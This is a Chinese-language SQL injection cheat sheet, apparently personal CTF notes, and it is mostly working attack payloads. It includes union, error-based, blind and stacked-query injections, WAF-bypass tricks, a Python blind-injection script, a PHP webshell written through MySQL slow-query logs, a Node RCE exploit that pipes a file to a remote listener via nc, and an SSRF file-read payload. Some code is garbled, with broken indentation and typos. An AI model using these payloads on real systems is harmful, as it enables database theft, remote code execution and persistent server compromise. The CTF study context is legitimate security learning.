# sql注入

找到注入位置，首先id=1'如果报错，那么尝试1 and 1=1回显和id=1相同，且 1 and 1=2回显不同，则为数字型注入；
找到注入位置，首先id=1'如果报错，那么尝试1'and 1=1#回显和id=1相同，且 1' and 1=2#回显不同，则为字符型注入；
看是否需要闭合引号


常用技巧——基本注入

Metadata
information_schema 数据库中,
schemata 表的 schema_name 列存储了所有数据库的名字。
tables 表的 table_name列存储了所有表的名字，table_schema 列存储了这个表对应的数据库的名字。
columns 表的 column_name列存储了所有列的名字，table_name列存储了这个列对应的表的名字。

猜数据库：select schema_name from information_schema.schemata
猜某库的表：select table_name from information_schema.tables where table_schema=’xxxxx’
猜某表的列：Select column_name from information_schema.columns where table_name=’xxxxx’
从列中选值：Select * from

连接字符串常用函数
CONCAT(str1,str2,...)
CONCAT_WS(SEPARATOR,str1,str2,...)--concat with separator
GROUP_CONCAT()，用来连接查询出来的很多行，上面两个都是连接列。
GROUP_CONCAT([DISTINCT] expr [,expr ...]
[ORDER BY {unsigned_integer | col_name | formula} [ASC | DESC] [,col ...]][SEPARATOR str_val])
详细讲解

初步测试
1=1--+
'or 1=1--+
"or 1=1--+
)or 1=1--+
')or 1=1--+
") or 1=1--+
"))or 1=1--+
此处考虑两个点，一个是闭合前面你的‘另一个是处理后面的‘，一般采用两种思路，闭合后面的引号或者注释掉，注释掉采用--+或者 #（%23）


1' union select 1,1,(select group_concat(schema_name) from information_schema.schemata)'查询所有的数据库名字。

使用-1来确保查询的结果不存在，否则会显示不出想要的结果。
group_concat：一个聚集函数，将查询中返回的同一个分组的值连接成一个字符串。本例子中使用这个函数来显示所有的数据库名字。
$input -1' union select 1,1,(select group_concat(table_name) from information_schema.tables where table_schema = 'ctftraining')'查询ctftraining这个库中所有表的名字。

$input -1' union select 1,1,(select group_concat(column_name) from information_schema.columns where table_name = "flag")'查询flag表中所有的列的名字。

$input id=-1' union select 1,1,(select group_concat(flag) from ctftraining.flag)'


# 字符型注入

2、字符型注入
当输入的参数为字符串时，称为字符型。字符型和数字型最大的一个区别在于，数字型不需要单引号来闭合，而字符串一般需要通过单引号来闭合的。

例如数字型语句：select * from table where id =3

则字符型如下：select * from table where name=’admin’

因此，在构造payload时通过闭合单引号可以成功执行语句：

测试步骤：
1、（1） 加单引号：select * from table where name=’admin’’

由于加单引号后变成三个单引号，则无法执行，程序会报错；

（2） 加 ’and 1=1 此时sql 语句为：select * from table where name=’admin’ and 1=1’ ,也无法进行注入，还需要通过注释符号将其绕过；

Mysql 有三种常用注释符：

-- 注意，这种注释符后边有一个空格

## 通过#进行注释

/* */ 注释掉符号内的内容

因此，构造语句为：select * from table where name =’admin’ and 1=1—’ 可成功执行返回结果正确；

（3） 加and 1=2— 此时sql语句为：select * from table where name=’admin’ and 1=2 –’则会报错

如果满足以上三点，可以判断该url为字符型注入。

2、查询字段数量

  URL：http://challenge-4334fe95b292f4f7.sandbox.ctfhub.com:10080/?id=1 order by 2#

当id=1 order by 2时，页面返回与id=1相同的结果；而id=1 order by 3时不一样，故字段数量是2。
3、查询SQL语句插入位置

URL：http://challenge-4334fe95b292f4f7.sandbox.ctfhub.com:10080/?id=-1 union select 1,2#


?id=0' order by 3#
?id=0' union select 1,2,group_concat(schema_name) from information_schema.schemata#
或?id=-1' union select 1,1,(SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata)#
?id=0' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()#
或?id=-1' union select 1,2,(SELECT GROUP_CONCAT(TABLE_NAME) FROM information_schema.tables WHERE TABLE_SCHEMA="ctftraining" )#
?id=0' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='news'#
或?id=-1' union select 1,2,(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name = 'flag')#
?id=0' union select 1,2,group_concat(id,title,content) from news#
或?id=-1' union select 1,2,(SELECT GROUP_CONCAT(flag) FROM ctftraining.flag)#


######例子：
select 字段1，字段2 from 表名 where username='kobe or 1=1'
1
解决办法很简单，前面的双引号我们用一个双引号给解决掉，后面的双引号我们用#给注释掉

kobe' or 1=1#
它整段代码就会变成select 字段1，字段2 from 表名 where username='kobe' or 1=1#'

/check.php?username=1' union select 1,2,3%23&password=1 //查找回显点位
1' union select 1,database()#
/check.php?username=1' union select 1,database(),version()%23&password=1//得到回显点位为2和3，查询当前数据库名及版本
/check.php?username=1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()%23&password=1 //爆表
/check.php?username=1' union select 1,2,group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='l0ve1ysq1'%23&password=1 // 爆破字段
/check.php?username=1' union select 1,2,group_concat(id,username,password) from l0ve1ysq1%23&password=1  //爆破数据


######payload：###########################

JDBC sql注入
//表名
dbName=myapp?useUnicode=true'	
se%6cect
sel<>ect
dbName=myapp?#'union/**/select/**/group_concat(SCHEMA_NAME)from(information_schema.schemata)#
//列名
dbName=myapp?useUnicode=true'union/**/select/**/group_concat(column_name)from(information_schema.columns)where(table_name='user')and(table_schema='myapp')#
dbName=myapp#'union/**/select/**/group_concat(column_name)from(information_schema.columns)where(table_name='user')and(table_schema='myapp')#
//值
dbName=myapp?useUnicode=true'union/**/select/**/group_concat(name)from(user)#
dbName=myapp#'union/**/select/**/group_concat(name)from(user)#
######
mysql中的information_schema 结构用来存储数据库系统信息
information_schema 结构中这几个表存储的信息，在注入中可以用到的几个表。information_schema.schemata	information_schema.tables		information_schema.columns		
group_concat(town)把同类的分组列出来
爆所有数据库名
union select group_concat(SCHEMA_NAME) from information_schema.schemata
得到当前库的所有表
select group_concat(table_name)from(information_schema.tables)where table_schema=database()
获得表的字段名
select group_concat(column_name)from(information_schema.columns)where(table_name='flag')

select column_name from information_schema.columns where table_name='users' and table_schema='dvwa';
获得字段值
select group_concat(name)from(user)
SCHEMATA ：存储数据库名的，
——>关键字段：SCHEMA_NAME，表示数据库名称

TABLES ：存储表名的

——>关键字段：TABLE_SCHEMA表示表所属的数据库名称；

——>关键字段：TABLE_NAME表示所属的表的名称

COLUMNS ：存储字段名的

——>关键字段：COLUMN_NAME表示字段名


# 数字型注入

1、数字型注入
当输入的参数为整形时，如果存在注入漏洞，可以认为是数字型注入。

测试步骤：
1、（1） 加单引号，URL：www.text.com/text.php?id=3’

对应的sql：select * from table where id=3’ 这时sql语句出错，程序无法正常从数据库中查询出数据，就会抛出异常；

（2） 加and 1=1 ,URL：www.text.com/text.php?id=3 and 1=1

对应的sql：select * from table where id=3’ and 1=1 语句执行正常，与原始页面无任何差异；

（3） 加and 1=2，URL：www.text.com/text.php?id=3 and 1=2

对应的sql：select * from table where id=3 and 1=2 语句可以正常执行，但是无法查询出结果，所以返回数据与原始网页存在差异

如果满足以上三点，则可以判断该URL存在数字型注入。



2、查询字段数量

URL：http://challenge-4334fe95b292f4f7.sandbox.ctfhub.com:10080/?id=1 order by 2#

当id=1 order by 2时，页面返回与id=1相同的结果；而id=1 order by 3时不一样，故字段数量是2。
3、查询SQL语句插入位置

URL：http://challenge-4334fe95b292f4f7.sandbox.ctfhub.com:10080/?id=-1 union select 1,2#

此时要先保证之前的数据查不出来，之后再union。id=-1数据不存在数据库中。可以看到位置2可以插入SQL语句。将2改为database（）发现被执行，此时可以在此处构造sql语句;
查询哪个段可以执行是，要让原本可以执行的id=1为id=-1，不让其回显，方便观察后面拼接的语句的执行情况
、猜出字段位（必须与内部字段数一致

4、猜数据库名

id = -1 union select 1,database(),3

5、联合查询（group_concat()）   点代表下一级
猜出当前数据库pentest中所有的表名。

id=-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='pentest'   
或
id=-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()

6、猜列名

id=-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_name='news'

7、猜数据

id=-1 union select 1,group_concat(id,title,content),3 from news 

　　　　
######
爆所有数据库名
select group_concat(SCHEMA_NAME) from information_schema.schemata
得到当前库的所有表
select group_concat(table_name)from(information_schema.tables)where table_schema=database()
获得表的字段名
select group_concat(column_name)from(information_schema.columns)where(table_name='flag')


# 报错注入

报错查询
######
发现可以用extractvalue()、updatexml()，错误信息能够显示当前使用的数据库名称为sqli
函数解释：
　　extractvalue()：从目标XML中返回包含所查询值的字符串。
　　EXTRACTVALUE (XML_document, XPath_string);
　　第一个参数：XML_document是String格式，为XML文档对象的名称，文中为Doc
　　第二个参数：XPath_string (Xpath格式的字符串)
　　concat:返回结果为连接参数产生的字符串。
　　当and被过滤时可以使用^和||绕过
例如
test"^updatexml(1,concat(0x7e,(select(group_concat(table_name))from(information_schema.tables)where(table_schema=database()))),1)#    //获取表名
test"^updatexml(1,concat(0x7e,(select(group_concat(column_name))from(information_schema.columns)where(table_name='flag'))),1)#              //获取列名
test"^updatexml(1,concat(0x7e,(select(group_concat(flag))from(flag))),1)#
//获取字段值
当获取字段值时提示Unknown column 'real_flag_1s_her' in 'field list'
推测该列没有被完全输出可以用regexp正则来匹配
test"^updatexml(1,concat(0x3a,(select(group_concat(column_name))from(information_schema.columns)where(table_name='users')&&(column_name)regexp('^r'))),1)#
然后在进行查询字段值
test"^updatexml(1,concat(0x3a,(select(group_concat(real_flag_1s_here))from(users)where(real_flag_1s_here)regexp('^f'))),1)#
发现字段值显示不完全且mid函数被过滤可以使用逆序输出
test"^updatexml(1,concat(0x3a,reverse((select(group_concat(real_flag_1s_here))from(users)where(real_flag_1s_here)regexp('^f')))),1)#  //逆序输出
　　


//查库
?id=1^extractvalue(1,concat(0x7e,database(),0x7e))#

//查表名
?id=1 and extractvalue(1,concat(0x7e,(select(group_concat(table_name))from(information_schema.tables)where(table_schema=database())),0x7e))--+
或
1'^extractvalue(1,concat(0x7e,(select(group_concat(table_name))from(information_schema.tables))))#
//查字段名
?id=1' and extractvalue(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_schema='geek' and table_name='l0ve1ysq1'),0x7e),1) #
1' and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_schema='geek' and table_name='l0ve1ysq1'),0x7e),1)#


//查字段值
  ?id=1 and extractvalue(1,concat(0x7e,(select flag from `flag`),0x7e))--+
1' and extractvalue(1,concat(0x7e,(select group_concat(id,0x7e,username,0x3a,password) from geek.l0ve1ysq1))) #
如果结果显示不全（多行）
1' and extractvalue(null,concat(0x7e,(select password from l0ve1ysq1 limit 1,1),0x7e))#
limit  后面带2个整数n 和 m，那么第一个数n就是查询出来队列的起点（从0开始），第二个是m是统计的总数目
如果结果长度不够
?id=1 and extractvalue(1,concat(0x7e,mid((select flag from flag),1,16),0x7e))#
如果多行且长度不够
1' and extractvalue(null,concat(0x7e,mid((select password from l0ve1ysq1 limit 15,1),16),0x7e))#

注意：当mid一些关键函数名被过滤可以使用正则匹配和逆序输出
例如下：
test"^updatexml(1,concat(0x3a,(select(group_concat(real_flag_1s_here))from(users)where(real_flag_1s_here)regexp('^f'))),1)#   //正则匹配
test"^updatexml(1,concat(0x3a,reverse((select(group_concat(real_flag_1s_here))from(users)where(real_flag_1s_here)regexp('^f')))),1)#  //逆序输出


    MID()函数用于从文本字段中提取字符。 SELECT MID(column_name,start[,length]) FROM table_name;
例如：
1' and extractvalue(null,concat(0x7e,mid((select password from l0ve1ysq1 limit 15,1),16),0x7e))#
参数 	描述
column_name 	必需。要提取字符的字段。
start 	必需。规定开始位置（起始值是 1）。
length 	可选。要返回的字符数。如果省略，则 MID() 函数返回剩余文本。
?id=1 and extractvalue(1,concat(0x7e,mid((select flag from flag),1,16),0x7e))--+


或者直接
?id=1 and extractvalue(1,(select flag from flag))--+


######3无select注入#####################
既然select绕不过，就换种思路，使用报错注入试试

payload:
1' and extractvalue(1,concat('~',database()))#
1' and extractvalue(0x0a,concat(0x0a,(database())))#  拿到数据库名supersqli




######
######拼接查询##########
######
关键的查询代码是 select $post['query']||flag from Flag

输入 1 或 0 查询结果如图，要想办法让 ||不是逻辑或
官方给的 payload 是1;set sql_mode=PIPES_AS_CONCAT;select 1

拼接一下就是select 1;set sql_mode=PIPES_AS_CONCAT;select 1||flag from Flag

关于 sql_mode : 它定义了 MySQL 应支持的 SQL 语法，以及应该在数据上执行何种确认检查，其中的PIPES_AS_CONCAT将 ||视为字符串的连接操作符而非 “或” 运算符

关于 sql_mode 更多可以查看这个链接 : MySQL sql_mode 说明

还有就是这个模式下进行查询的时候，使用字母连接会报错，使用数字连接才会查询出数据，因为这个||相当于是将 select 1 和 select flag from flag 的结果拼接在一起

hhhh然后就是我上面刚刚求解的啦

关于非预期解 : *,1

拼接一下，不难理解 :select *,1||flag from Flag

等同于select *,1 from Flag


# 绕过姿势

##  select可以用
selselectect
SelECT
SELec\x74
/*!sElecT*/
##  or可以用
oorr
Or
o\x72
##  union可以用
uniunionon
UNIoN
  unio\x6e
##  空格可以用
#
--
//
    #双写空格
/**/
%00
%2520
或者使用括号，例如：id=1'and(1=1)
##  =号可以用like   
例如：
where table_schema='geek' and table_name='l0ve1ysq1'#
where(table_schema)like('geek')and(table_name)like('l0ve1ysq1')
## substr过滤了不能用
另外一个骚操作{left(),right()}
######异或绕过
在爆flag的时候发现有过滤 :select,show,""……很是难受，后来在师傅的博客上看到了这种方法：
id=1^(if((ascii(substr((select(flag)from(flag)),1,1))=102),0,1))
1^1=0 ，
0^0=0 ，
0^1=1
1^1^1=1，
 1^1^0=0
构造payload:1^ascii(mid(database(),1,1)=98)^0
注意这里会多加一个^0或1是因为在盲注的时候可能出现了语法错误也无法判断,而改变这里的0或1,如果返回的结果是不同的,那就可以证明语法是没有问题的
不用异或
id=(ascii(substr((select(flag)from(flag)),1,1))<128)


# 布尔盲注

判断布尔盲注
/image.php?id=if(1=1,1,5)	True
/image.php?id=if(1=2,1,5)	False
条件为真时?id=1，回显第一张图片，条件为假时?id=5，没有id=5的图片，什么都没有。即可作为布尔盲注判断条件
测试
id=if(length(database())>4,1,5)
id=if((ascii(mid(database(),1,1))=1),1,5)

基础函数
ASCII(str)
返回字符串str最左面字符的ASCII代码值,如果str是空字符串,返回0,如果str是NULL,返回NULL.

left(a,b) //从左侧截取 a 的前 b 位

mid(column_name,start[,length]) //从位置start开始，截取column_name字符串的length位，与substr作用相同

substr(string, start, length) //从位置start开始，截取字符串string的length长度，与mid作用相同

ascii() //将某个字符转换成ascii码

ord() //将某个字符转换成ascii码，同ascii()

>>>"{} {}".format("hello", "world")    # 不设置指定位置，按默认顺序
'hello world'

>>> "{1} {0} {1}".format("hello", "world")  # 设置指定位置
'world hello world'

布尔盲注一般需要写脚本
参考脚本：/Users/liao/Desktop/ctf比赛工具备忘/sublime脚本/blindbool.py
<<<
import requests
import string

#myurl = 'http://eci-2ze8j3xqhbs4y2thbqra.cloudeci1.ichunqiu.com/image.php'


burp0_url = "http://challenge-39c494c21dcbc571.sandbox.ctfhub.com:10800/image.php"
burp0_cookies = {"UM_distinctid": "17b00d2a2a36a9-057bcca50067cd-35637203-13c680-17b00d2a2a4411", "PHPSESSID": "cb6q9ino849dbgp5sb47b2os8o"}
burp0_headers = {"Upgrade-Insecure-Requests": "1", "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.69 Safari/537.36", "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9", "Accept-Encoding": "gzip, deflate", "Accept-Language": "zh-CN,zh;q=0.9", "Connection": "close"}
#requests.get(burp0_url, headers=burp0_headers, cookies=burp0_cookies)

allstr = '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!"#$%&\'()*+,-./:;<=>?@[\]^_`{|}~'

#payload = '?id=if((ascii(mid(database(),{},1))={}),1,5)'.format(i,ord(s))

#payload = '?id=if(ascii(mid((select/**/group_concat(table_name)/**/from/**/information_schema.tables/**/where/**/table_schema=\'ctf\'),{},1))={},1,5)'.format(i,ord(s))

#payload = '?id=if(ascii(mid((select/**/group_concat(username,password)/**/from/**/ctf.users),{},1))={},1,5)'.format(i,ord(s))

info = ''
for i in range(1,50):
    for s in allstr:
        payload = '?id=if((ascii(mid(database(),{},1))={}),1,5)'.format(i,ord(s))
        r = requests.get(url=burp0_url+payload, headers=burp0_headers, cookies=burp0_cookies)
        if len(r.text) > 4000:
             info += s
             print(info)

>>>>

?id=1 and length(database())=4#    判断数据库长度
?id=1 and substr(database(),4,1)=‘i’#     库名第四个字符是i
?id=1 and (select COUNT(*) from information_schema.tables where table_schema=database())=2#
#query_success#当前库sqli有2张表

?id=1 and length(select table_name from information_schema.tables where table_schema=database() limit 0,1)=4
#query_success
#当前库sqli的第一张表表名长度为4
?id=1 and substr((select table_name from information_schema.tables where table_schema=database() limit 1,1),4,1)=‘g’
#query_success
#当前库sqli的第二张表表名的第四个字符是g
?id=1 and (select COUNT(*) from information_schema.columns where table_schema=database() and table_name=‘flag’)=2
#query_success
#当前库sqli表flag的列数为2
?id=1 and length(select columns from information_schema.columns where table_schema=database() and table_name=‘flag’ limit 0,1)=4
#query_success
#当前库sqli表flag的第二列列名长度为4
?id=1 and substr((select columns_name from information_schema.columns where table_schema=database() and table_name=‘flag’ limit 1,1),4,1)=‘g’
#query_success
#当前库sqli表flag的第二列列名第四个字符为g
?id=1 and substr((select flag from sqli.flag),i，1)=“}”
#query_success
#flag的最后一个字符是}
#这里的j是计数变量j从1自增1得到的值

时间盲注
?id=1 and sleep(5)


# 判断过滤

基础过滤测试 union 、select 、information_schema试试有没有被过滤

?username=admin&password=pwd %27 union select 1 %23

具体回显如下:只保留了 1# ,这就说明被检测到了union和select
check the manual that corresponds to your MariaDB server version for the right syntax to use near '1#'' at line 1


# sqlmap工具

sqlmap -u "http://challenge-57855a3eaaf74a1b.sandbox.ctfhub.com:10800/image.php?id=3"

使用sqlmap -u  "http://challenge-94b51247b7b2ac6f.sandbox.ctfhub.com:10800/image.php?id=3"  --tamper  space2mysqlblank  --technique=B  --level 5  --current-db

对waf进行绕过

--dbs 目标服务器中有什么数据库，常用，直接用--dbs
--tables 目标数据库有什么表，常用，直接用--tables
--columns 目标表中有什么列，常用，直接用--colums
--schema 目标数据库数据库系统管理模式。
--count 查询结果返回一个数字，即多少个。
--dump 查询指定范围的全部数据。例： --dump -D admin -T admin -C username
--dump-all 查询全部数据。例： --dump-all --exclude-sysdbs
--search 搜索列、表和/或数据库名称。
--comments 检索数据库的备注。
-D DB 指定从某个数据库查询数据，常用。例： -D admindb
-T TBL 指定从某个表查询数据，常用。例： -T admintable
-C COL 指定从某个列查询数据，常用。例： -C username


# 慢查询

如果登录了phpMyadmin没有办法直接写入文件，可以使用慢查询日志来进行文件写入。
关于慢查询日志相关知识点可以参考 https://www.geek-share.com/detail/2702031320.html
简单的说就是在mysql中，查询超过10秒的语句会被写到慢查询日志文件中去，一般默认是不开启的。利用这个特性就可以进行文件写入。

1.利用过程
首先查询slow的配置。

show variables like '%slow_query_log%';
首先是开启日志

set global slow_query_log=1;

然后设置log日志的位置，设置为web目录下

set global slow_query_log_file='C:\\phpStudy\\WWW\\cs.php';

查看下是否修改成功

show variables like '%slow_query_log%';
//查看没有变化使用show  global variables like '%slow_query_log%';

触发慢查询日志

select '<?php echo system($_GET["cmd"]);?>' or sleep(11);

查询一个webshell，查询记录就会被添加到slow_query_log_file变量所指向的位置，这里fuzz黑名单可知一句话木马中常见的关键词被过滤了，绕过一下即可：1);select '<?php $_REQUEST[a]($_REQUEST[b])?>';--+

访问设置好的目录，可以看到已经成功了，getshell同理。
sleep函数在黑名单中因此不能直接使用，这里有一个考点：慢查询日志只会记录超过long_query_time时间的查询语句，因此要在写入webshell的sql语句中超过执行耗时命令，由于union和sleep都被过滤所以需要一定的绕过技巧，最简单的方式应该是修改long_query_time的值。
1);setglobal long_query_time=0.000001;--+
1);show variables like 'long_query_time';--+


# 堆叠注入

测试堆叠注入
;select 1,2,3,4;
0';show databases;#

payload：
-1';use supersqli;show tables;#
0';show tables;##  查表
payload：
-1';use supersqli;show columns from `1919810931114514`;# 
0';show columns from words;#		   查字段
绕过select过滤的payload：
方法一：

-1';use supersqli;set @sql=concat('s','elect `flag` from `1919810931114514`');PREPARE stmt1 FROM @sql;EXECUTE stmt1;#

1';sEt @a=concat("sel","ect flag from `1919810931114514`");prepare hello from @a;execute hello;#
注：set 语句为已存在的变量赋值，PREPARE创建SQL语句，EXECUTE执行SQL语句。sql中有一些保留字，当你的字段名是它的保留字时，这个时候sql语句的字段不加``就会报错。
就像是函数一样，prepare准备一个函数的定义，set设定函数的参数，execute传参执行函数，@a这种就像是变量名一样，自己用记得释放。
方法二：
1.将words表改名为word1或其它任意名字 :    rename table words to new_word;

2.1919810931114514改名为words  :  rename table 1919810931114514 to new_19198;

3.将新的word表插入一列，列名为id : alter table new_19198 add id int unsigned not Null auto_increment primary key;

4.将flag列改名为data : alert table new_19198 change flag data varchar(100);

1’;rename table Flag to new_19198;alter table new_19198 add id int unsigned not Null auto_increment primary key; alert table new_19198 change flag data varchar(100);#
方法三：

这里我们用到handler这个东西

HANDLER … OPEN语句打开一个表，使其可以使用后续HANDLER … READ语句访问，该表对象未被其他会话共享，并且在会话调用HANDLER … CLOSE或会话终止之前不会关闭
1';handler FlagHere open;handler FlagHere read first;handler FlagHere close;#


# max_allowed_packet特性

如果存在max_allowed_packet,web服务使用nodejs，waf数据保存在mysql中，

结合以上两点信息，可以知道此web服务使用nodejs，并且waf数据保存在mysql中，而注册数据保存在postgresql中，同时可以利用mysql的max_allowed_packet特性绕过waf，并结合nodejs postgres包的RCE漏洞进行利用，给出如下exp.py。
from random import randint
import requests
import sys
## payload = "union"
def exp(url, cmd):
print(cmd)
    payload = """','')/*%s*/returning(1)as"\\'/*",(1)as"\\'*/-(a=`child_process`)/*",(2)as"\\'*/-(b=`%s`)/*",(3)as"\\'*/-console.log(process.mainModule.require(a).exec(b))]=1//"--"""% (' '* 1024* 1024* 16, cmd)
    username = str(randint(1, 65535)) + str(randint(1, 65535)) + str(randint(1, 65535))
    data = { 'username': username + payload,'password': 'ABCDEF'}
print('ok')
    r = requests.post(url, data = data)
print(r.content)
if __name__ == '__main__':
    exp(sys.argv[1], sys.argv[2])
    
    执行“python3 exp.py http://ip:端口/register "cat flag.txt|nc ip 端口"”，如下：
远程服务器监听9999端口，获得flag。


# 联合注入创建临时记录

通过联合注入，创建临时的一条记录，然后再登录
由于只能通过admin账户登录,因此让虚拟用户的名字是admin 同时密码转换成了md5存储(猜测应该是为了保护用户的隐私,md5不可逆,这就让即使身为管理员也不能知道用户密码)于是在构造的时候要注意数据库密码应该是md5模式的.同时登入时输入对应的明文密码即可.
name=1'union select 1,'admin','c4ca4238a0b923820dcc509a6f75849b'#&pw=1


# 结合php反序列化

<?php

class UserInfo
{
    public $name = "";
    public $age = 0;
    public $blog = "";

    public function __construct($name, $age, $blog)
    {
        $this->name = $name;
        $this->age = (int)$age;
        $this->blog = $blog;
    }

    function get($url)
    {
        $ch = curl_init();                                   //初始化一个curl会话

        curl_setopt($ch, CURLOPT_URL, $url);                 //设置需要抓取的URL
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);         //设置cURL 参数，要求结果保存到字符串中还是输出到屏幕上
        $output = curl_exec($ch);                            //运行cURL，请求网页
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        if($httpCode == 404) {
            return 404;
        }
        curl_close($ch);          //关闭一个curl会话，唯一的参数是curl_init()函数返回的句柄

        return $output;
    }

    public function getBlogContents ()
    {
        return $this->get($this->blog);
    }

    public function isValidBlog ()
    {
        $blog = $this->blog;
        return preg_match("/^(((http(s?))\:\/\/)?)([0-9a-zA-Z\-]+\.)+[a-zA-Z]{2,6}(\:[0-9]+)?(\/\S*)?$/i", $blog);
    }

}

 审计源码发现其中get()函数存在SSRF(服务端请求伪造)漏洞。

根据报错信息可以知道网站的储存目录，以及数据库里的数据都是以序列化方式储存。因此只要访问/var/www/html/flag.php就可以拿到flag，但通过http(s)协议无法读到flag，curl不仅支持http(s),还支持file协议，所以可以通过file协议读文件

0/**/union/**/select 1,2,3,'O:8:"UserInfo":3:{s:4:"name";s:4:"test";s:3:"age";i:1;s:4:"blog";s:29:"file:///var/www/html/flag.php";}'#